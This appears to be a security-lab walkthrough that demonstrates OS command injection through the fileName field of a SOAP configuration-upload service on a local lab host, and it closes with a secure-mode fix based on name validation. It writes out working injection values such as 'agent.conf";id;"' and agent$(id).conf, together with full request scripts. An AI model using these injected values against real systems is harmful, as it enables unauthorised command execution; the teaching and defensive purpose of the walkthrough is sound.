# Walkthrough — Legacy agent service: a base64 configuration upload

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/AgentConfig` ·
**Worker:** `config-agent-01` (Debian, `/bin/sh` = dash)

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/AgentConfig?wsdl"
   ```

   `UploadConfig` takes `fileName` (`xsd:string`) and `content` (`xsd:base64Binary`, up to 64 KB decoded). The
   response returns the staging checks: `settings` (the number of `key=value` lines) and `preview` (the first
   lines of the staged file). `ListConfigs` lists the staged files.

## 2. Upload a configuration file

2. Encode a small file and send it:

   ```bash
   printf 'interval=60\nretries=3\n' > fra1-agent.conf
   CONTENT=$(base64 -w0 fra1-agent.conf)
   upload() {   # upload <fileName as XML text>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H 'SOAPAction: "urn:nexaops:agent:config:v1/UploadConfig"' --data-binary @- "$NX/soap/AgentConfig" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:config:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>
       <t:UploadConfig><fileName>$1</fileName><content>$CONTENT</content></t:UploadConfig>
     </soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   upload fra1-agent.conf
   ```

   The answer: `<settings>2</settings>` and `<preview><item>interval=60</item><item>retries=3</item></preview>`.
   Content that is not base64 gets a `soap:Client` fault.

## 3. Test the file name

3. The content is base64 — the shell never sees it as text. The name is plain text. Try a name with a quote:

   ```bash
   upload 'agent.conf"x'
   ```

   `<preview>` now shows a shell error (`/bin/sh: 1: Syntax error: Unterminated quoted string`): the name sits
   between double quotes in a command line.

## 4. Execute the objective

4. ```bash
   upload 'agent.conf";id;"'
   ```

   `<preview>` holds `uid=10001(svc-agent) gid=10001(svc-agent) groups=10001(svc-agent)` (beside a few errors
   from the broken command line). `agent$(id).conf` and ``agent.conf`id` `` run `id` too: there its output
   becomes part of a file name, which the `grep` and `head` errors in `<preview>` then show.

The same request as raw HTTP:

```http
POST /soap/AgentConfig HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:config:v1/UploadConfig"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:config:v1"><soapenv:Header><wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username><wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken></wsse:Security></soapenv:Header><soapenv:Body><t:UploadConfig><fileName>agent.conf";id;"</fileName><content>aW50ZXJ2YWw9NjAKcmV0cmllcz0zCg==</content></t:UploadConfig></soapenv:Body></soapenv:Envelope>
```

## How completion is detected

`id` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks the
lab solved when `config-agent-01` reports an `id` execution inside a `config.upload` operation in vulnerable mode.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `fra1-agent.conf` still uploads, with the same settings count and preview.
3. `agent.conf";id;"` now gets a `soap:Client` fault: `fileName may only contain letters, digits, dots, dashes
   and underscores, and end in .conf, .cfg, .ini, .properties, .yaml, .yml or .json.`

## Why the fix works

```python
if not NAME_RE.fullmatch(name):        # one plain name with a configuration suffix
    raise UserError(NAME_RULE)
settings = sum(1 for line in text.splitlines() if SETTING_LINE.match(line))   # the checks in Python
preview = text.splitlines()[:5]
```

The name is checked as a whole and is never part of a command line, so a quote in it has nothing to break out of.
